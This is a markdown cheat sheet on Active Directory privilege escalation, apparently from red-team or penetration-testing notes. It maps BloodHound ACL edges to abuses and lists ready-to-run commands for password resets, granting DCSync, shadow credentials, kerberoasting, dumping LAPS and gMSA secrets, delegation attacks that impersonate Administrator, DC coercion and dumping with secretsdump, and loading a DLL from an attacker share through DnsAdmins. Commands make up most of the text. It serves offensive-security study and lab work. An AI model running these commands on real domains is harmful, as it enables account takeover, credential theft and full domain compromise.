# ACL abuse and delegation — BloodHound edge → command

> **What is going on.** Every AD object carries a list of who may do what to it; a BloodHound edge is one such entry (or a delegation setting). Each abuse below converts *"I may modify this object"* into *"I can authenticate as it"* (reset its password, add my key, add an SPN and roast it) or *"I may impersonate other users to it"* (delegation). Background: [00-concepts.md §3](00-concepts.md#3-authorisation-everything-is-an-object-with-an-acl) and the delegation rows of the table in [§2](00-concepts.md#2-two-login-protocols).

Variables: see [00-methodology.md](00-methodology.md). `bloodyAD` shorthand used below:

```bash
B="bloodyAD -d $DOM -u $U -p $P --host $DC"        # hash: -p :$H     kerberos: -k
```

## 1. Edge → abuse

| You have (edge) | On a… | Do |
|---|---|---|
| **GenericAll** | user | reset password, or shadow credentials, or targeted kerberoast (stealthier: no password change) |
| | group | add yourself |
| | computer | RBCD, or shadow credentials, or read LAPS |
| | OU / container | grant yourself rights that inherit to children (`dacledit.py -inheritance`) |
| **GenericWrite** | user | shadow credentials · targeted kerberoast (add SPN) · logon script (`scriptPath`) |
| | computer | RBCD (`msDS-AllowedToActOnBehalfOfOtherIdentity`) · shadow credentials |
| | group | add member |
| **WriteDACL** | any | grant yourself GenericAll / DCSync, then continue |
| **WriteOwner** | any | make yourself owner → owners can WriteDACL → as above |
| **ForceChangePassword** (User-Force-Change-Password) | user | reset password without knowing the old one |
| **AddMember / AddSelf** | group | join it |
| **AllExtendedRights** | user | reset password · computer: read LAPS |
| **ReadLAPSPassword** | computer | local admin password |
| **ReadGMSAPassword** | gMSA | its NT hash |
| **DCSync** (GetChanges + GetChangesAll) | domain | dump everything |
| **AddKeyCredentialLink** | user/computer | shadow credentials |
| **WriteSPN** | user | targeted kerberoast |
| **AllowedToDelegate** | — | constrained delegation, §4 |
| **AllowedToAct** | computer | RBCD already configured, §3 (skip to `getST`) |
| **GPO write** (GenericWrite/WriteDACL on a GPO) | linked OU | immediate scheduled task on every computer in it (`pyGPOAbuse.py`) |
| **Owns** | any | same as WriteOwner done |

## 2. Commands

```bash
# --- password reset
$B set password <victim> 'NewPassw0rd!'
net rpc password <victim> 'NewPassw0rd!' -U "$DOM/$U%$P" -S $DC
rpcclient -U "$DOM/$U%$P" $DC -c "setuserinfo2 <victim> 23 'NewPassw0rd!'"

# --- group membership
$B add groupMember "<GROUP>" $U
net rpc group addmem "<GROUP>" $U -U "$DOM/$U%$P" -S $DC
$B get object "<GROUP>" --attr member

# --- owner, then DACL
owneredit.py -action write -new-owner $U -target <victim> $DOM/$U:"$P" -dc-ip $DC
$B set owner <victim> $U
dacledit.py -action write -rights FullControl -principal $U -target <victim> $DOM/$U:"$P" -dc-ip $DC
$B add genericAll <victim> $U
dacledit.py -action write -rights DCSync -principal $U -target-dn "DC=corp,DC=local" $DOM/$U:"$P" -dc-ip $DC
$B add dcsync $U

# --- shadow credentials (needs a DC with PKINIT; result = the victim's NT hash, no password change)
certipy shadow auto -u $U@$DOM -p "$P" -account <victim> -dc-ip $DC
pywhisker.py -d $DOM -u $U -p "$P" --target <victim> --action add        # then gettgtpkinit.py + getnthash.py
$B add shadowCredentials <victim>

# --- targeted kerberoast / AS-REP
targetedKerberoast.py -d $DOM -u $U -p "$P" --dc-ip $DC --request-user <victim>
$B set object <victim> servicePrincipalName -v 'http/whatever'
$B add uac <victim> -f DONT_REQ_PREAUTH

# --- LAPS / gMSA
nxc ldap $DC -u $U -p "$P" -M laps
$B get search --filter '(ms-mcs-admpwdexpirationtime=*)' --attr ms-mcs-admpwd,msLAPS-Password
nxc ldap $DC -u $U -p "$P" --gmsa
gMSADumper.py -u $U -p "$P" -d $DOM
$B get object 'GMSA$' --attr msDS-ManagedPassword

# --- re-enable / fix accounts you control
$B remove uac <victim> -f ACCOUNTDISABLE
$B set object <victim> logonHours        # clear logon-hours restriction
```

```powershell
# from Windows (PowerView)
Set-DomainUserPassword -Identity victim -AccountPassword (ConvertTo-SecureString 'NewPassw0rd!' -AsPlainText -Force)
Add-DomainGroupMember -Identity 'GROUP' -Members 'me'
Set-DomainObjectOwner -Identity victim -OwnerIdentity me
Add-DomainObjectAcl -TargetIdentity victim -PrincipalIdentity me -Rights All
Add-DomainObjectAcl -TargetIdentity "DC=corp,DC=local" -PrincipalIdentity me -Rights DCSync
Set-DomainObject -Identity victim -Set @{serviceprincipalname='x/y'}
.\Whisker.exe add /target:victim
```

Clean-up matters in shared labs: remove the SPN / group membership / ACE you added; reset passwords only when no quieter edge exists.

## 3. Resource-based constrained delegation (RBCD)

Need: write on the **target computer** object (GenericWrite/GenericAll/WriteDACL/AllowedToAct) **and** an account with an SPN you control
(a computer you add when MachineAccountQuota > 0, or any machine account hash you already own).

```bash
addcomputer.py -computer-name 'EVIL$' -computer-pass 'Passw0rd!' -dc-ip $DC $DOM/$U:"$P"
rbcd.py -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write -dc-ip $DC $DOM/$U:"$P"
getST.py -spn cifs/target.$DOM -impersonate Administrator -dc-ip $DC $DOM/'EVIL$':'Passw0rd!'
export KRB5CCNAME=$PWD/Administrator@cifs_target.$DOM@${DOM^^}.ccache
secretsdump.py -k -no-pass target.$DOM;   psexec.py -k -no-pass target.$DOM
```

- Impersonated user must not be in *Protected Users* or flagged "sensitive, cannot be delegated" → pick another admin.
- MAQ = 0 and no machine account → RBCD with a normal user is possible (U2U + set the user's NT hash as session key: search `RBCD SPN-less`).
- Typical sources of the write right: relay of a computer's auth to LDAP (`--delegate-access`), GenericWrite edge, being *creator* of the computer object.

## 4. Constrained delegation (`msDS-AllowedToDelegateTo`)

```bash
findDelegation.py $DOM/$U:"$P" -dc-ip $DC
# account with "TrustedToAuthForDelegation" (protocol transition): impersonate anyone to the listed SPN
getST.py -spn cifs/target.$DOM -impersonate Administrator -dc-ip $DC $DOM/svc_acct:"$P"       # or -hashes :$H
# the service class in the ticket is not protected → swap it
getST.py -spn time/target.$DOM -altservice cifs/target.$DOM -impersonate Administrator …
```

Without protocol transition (Kerberos-only) you need a forwardable ticket from the victim → combine with RBCD on the delegating account.

## 5. Unconstrained delegation

Host with `TRUSTED_FOR_DELEGATION` caches the TGT of everyone who authenticates to it. Get admin on it, coerce the DC, collect `DC$`'s TGT:

```powershell
.\Rubeus.exe monitor /interval:5 /nowrap /filteruser:DC01$
```

```bash
PetitPotam.py -u $U -p "$P" -d $DOM uncon.$DOM dc01.$DOM       # or printerbug.py
# paste the base64 ticket → ticket.kirbi → ticketConverter.py → KRB5CCNAME → DCSync
secretsdump.py -k -no-pass -just-dc $DOM/'DC01$'@dc01.$DOM
```

From Linux with only the unconstrained machine's **hash** (no shell): add a DNS record pointing to you + an SPN on that account,
run `krbrelayx.py -hashes :<machine hash>`, coerce to that name.

## 6. Privileged built-in groups

| Group | Abuse |
|---|---|
| Backup Operators | `reg.py … backup -o '\\ATT\share'` of SAM/SYSTEM/SECURITY on the DC → machine hash → DCSync; or `diskshadow` + `robocopy /b` to copy `ntds.dit` |
| Server Operators | change a service binary path on the DC (`sc config VSS binPath= …`), start it → SYSTEM |
| Account Operators | create/modify non-protected users and groups → add to *Exchange Windows Permissions*, LAPS readers, etc. |
| DnsAdmins | `dnscmd dc01 /config /serverlevelplugindll \\ATT\s\x.dll` + restart DNS → SYSTEM on the DC |
| Print Operators | `SeLoadDriverPrivilege` → load a vulnerable driver |
| Group Policy Creator Owners / GPO write | new GPO / edit → scheduled task as SYSTEM |
| Exchange Windows Permissions | WriteDACL on the domain → DCSync |
| Remote Management Users / Remote Desktop Users | shell via WinRM / RDP |
| Schema Admins, Enterprise Admins, Key Admins, Enterprise Key Admins | forest-wide / shadow credentials on DCs |
| Cert Publishers / CA managers | [04-adcs.md](04-adcs.md) ESC5/ESC7 |
